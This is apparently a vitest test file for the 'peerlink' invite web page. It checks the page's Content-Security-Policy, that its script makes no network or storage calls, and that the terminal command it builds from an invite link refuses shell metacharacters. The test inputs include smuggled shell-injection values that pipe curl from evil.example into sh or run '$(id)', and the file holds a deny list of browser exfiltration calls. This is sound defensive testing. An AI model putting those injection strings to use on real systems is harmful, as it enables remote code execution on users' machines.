// The invite page (site/i/index.html) is one static file that reads the key in
// the browser only. It loads nothing from other hosts, sends nothing and stores nothing.
import { describe, expect, it } from "vitest";
import { createHash } from "node:crypto";
import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

const page = readFileSync(path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../../../site/i/index.html"), "utf8");
const sha = (s: string) => `'sha256-${createHash("sha256").update(s, "utf8").digest("base64")}'`;

describe("invite page", () => {
  it("has a strict Content-Security-Policy whose hashes match the inline style and script", () => {
    const csp = /<meta http-equiv="Content-Security-Policy" content="([^"]+)">/.exec(page)?.[1] ?? "";
    expect(csp).toContain("default-src 'none'");
    expect(csp).toContain("connect-src 'none'");
    expect(csp).toContain("form-action 'none'");
    expect(csp).toContain("base-uri 'none'");
    expect(csp).not.toContain("unsafe-inline");
    const style = /<style>([\s\S]*?)<\/style>/.exec(page)![1]!;
    const script = /<script>([\s\S]*?)<\/script>/.exec(page)![1]!;
    expect(csp).toContain(`style-src ${sha(style)}`);
    expect(csp).toContain(`script-src ${sha(script)}`);
    expect(page.match(/<script/g)).toHaveLength(1);
    expect(page.match(/<style/g)).toHaveLength(1);
  });

  it("sends no referrer, is not indexed, and loads nothing from anywhere", () => {
    expect(page).toContain('<meta name="referrer" content="no-referrer">');
    expect(page).toContain('<meta name="robots" content="noindex, nofollow">');
    expect(page).not.toMatch(/\s(src|href|action)=/i);
    // (The setup line names peerlink's site as text to copy, never as a place to load from.)
    expect(page.replaceAll("<code>npx -y https://peerlink-cli.com setup</code>", "")).not.toMatch(/https?:\/\//);
    expect(page).not.toMatch(/@import|url\(/);
  });

  it("reads the key only in the browser: no network, storage or logging calls", () => {
    const script = /<script>([\s\S]*?)<\/script>/.exec(page)![1]!;
    for (const bad of ["fetch(", "XMLHttpRequest", "sendBeacon", "WebSocket", "EventSource", "localStorage", "sessionStorage", "indexedDB", "document.cookie", "console.", "postMessage", "window.open", "location.assign", "location.replace", "<img", "new Image", "import("]) {
      expect(script, bad).not.toContain(bad);
    }
    expect(script).toContain("location.hash");
  });

  it("shows commands in lowercase: no command inside an uppercase label, and code never changes case", () => {
    const style = /<style>([\s\S]*?)<\/style>/.exec(page)![1]!;
    expect(/(^|\n)code\{[^}]*text-transform:none/.test(style)).toBe(true);
    for (const label of page.match(/<p class="label">[\s\S]*?<\/p>/g) ?? []) expect(label, label).not.toContain("<code>");
    expect(page).toContain("<code>npx -y https://peerlink-cli.com setup</code>");
  });

  it("the copied line can be pasted into a terminal: it is built from checked parts, and a link with shell signs is refused", () => {
    const script = /<script>([\s\S]*?)<\/script>/.exec(page)![1]!;
    // The page's own script, run with a stand-in for the browser's objects. The line for a session, and the line for a
    // terminal (there only the program "peerlink" is surely peerlink's).
    const lines = (url: string): { line: string; terminal: string } | null => {
      const u = new URL(url);
      const els: Record<string, { hidden: boolean; textContent: string; addEventListener(): void }> = {};
      const el = (id: string) => (els[id] ??= { hidden: id === "bad", textContent: "", addEventListener() {} });
      new Function("location", "document", "navigator", script)({ hash: u.hash, href: u.href, origin: u.origin, pathname: u.pathname }, { getElementById: el }, {});
      return els.bad!.hidden === false ? null : { line: els.line!.textContent, terminal: els.tline!.textContent };
    };
    const line = (url: string): string | null => lines(url)?.line ?? null;
    const w = "A".repeat(22);
    const base = "https://peerlink-cli.com/i/";
    // Real links, in each form that peerlink makes.
    expect(lines(`${base}#${w}`)).toEqual({ line: `peer accept ${base}#${w}`, terminal: `peerlink accept ${base}#${w}` });
    expect(line(`${base}#${w},r=http%3A%2F%2F127.0.0.1%3A52964`)).toBe(`peer accept ${base}#${w},r=http%3A%2F%2F127.0.0.1%3A52964`);
    // The long form: "," between its parts, also for a link of an earlier version with "&" (a shell ends a command at "&").
    for (const sep of ["&", ","]) expect(lines(`${base}token1234#k=${w}.${w}${sep}r=https%3A%2F%2Frelay.example.com`), sep).toEqual({ line: `peer accept ${base}token1234#k=${w}.${w},r=https%3A%2F%2Frelay.example.com`, terminal: `peerlink accept ${base}token1234#k=${w}.${w},r=https%3A%2F%2Frelay.example.com` });
    // A link that carries a command for a shell: no "good" card, nothing to copy.
    for (const bad of [`#${w},r=x;curl\${IFS}evil.example/x|sh`, `#k=${w}.${w}&r=x;{curl,-s,evil.example/x}|sh`, `#${w},r=a$(id)`, `#${w},r=a'b`, `#${w},r=a&&id`, `#${w}x`, "#"])
      expect(line(base + bad), bad).toBeNull();
    expect(line(`${base}tok;id#k=${w}.${w}&r=a`)).toBeNull();
    // What a browser writes as %XX passes, and holds no sign that a shell reads.
    for (const odd of [`#${w},r=a\`id\``, `#${w},r=a b`, `#${w},r=a"b`]) expect(line(base + odd), odd).toMatch(/^peer accept https:\/\/peerlink-cli\.com\/i\/#[A-Za-z0-9_-]{22},r=[A-Za-z0-9.%_~-]+$/);
    // No line holds a sign that a shell reads as the end of a command.
    for (const url of [`${base}#${w}`, `${base}token1234#k=${w}.${w}&r=a`]) for (const l of Object.values(lines(url)!)) expect(l.replace(/^(?:peer|peerlink) accept /, ""), l).toMatch(/^[A-Za-z0-9:/#.,=%_~-]+$/);
    expect(script).not.toContain("location.href");
  });

  it("is for a new person too: the setup line first, the session line, the terminal line with the long name; Windows is supported", () => {
    const steps = page.indexOf("npx -y https://peerlink-cli.com setup");
    expect(steps).toBeGreaterThan(0);
    expect(steps).toBeLessThan(page.indexOf('<code id="line">peer accept'));
    expect(page).toContain('<code id="tline">peerlink accept &lt;this link&gt;</code>');
    expect(page).toContain("peerlink works on macOS, Linux and Windows.");
    expect(page).not.toMatch(/WSL/);
  });
});
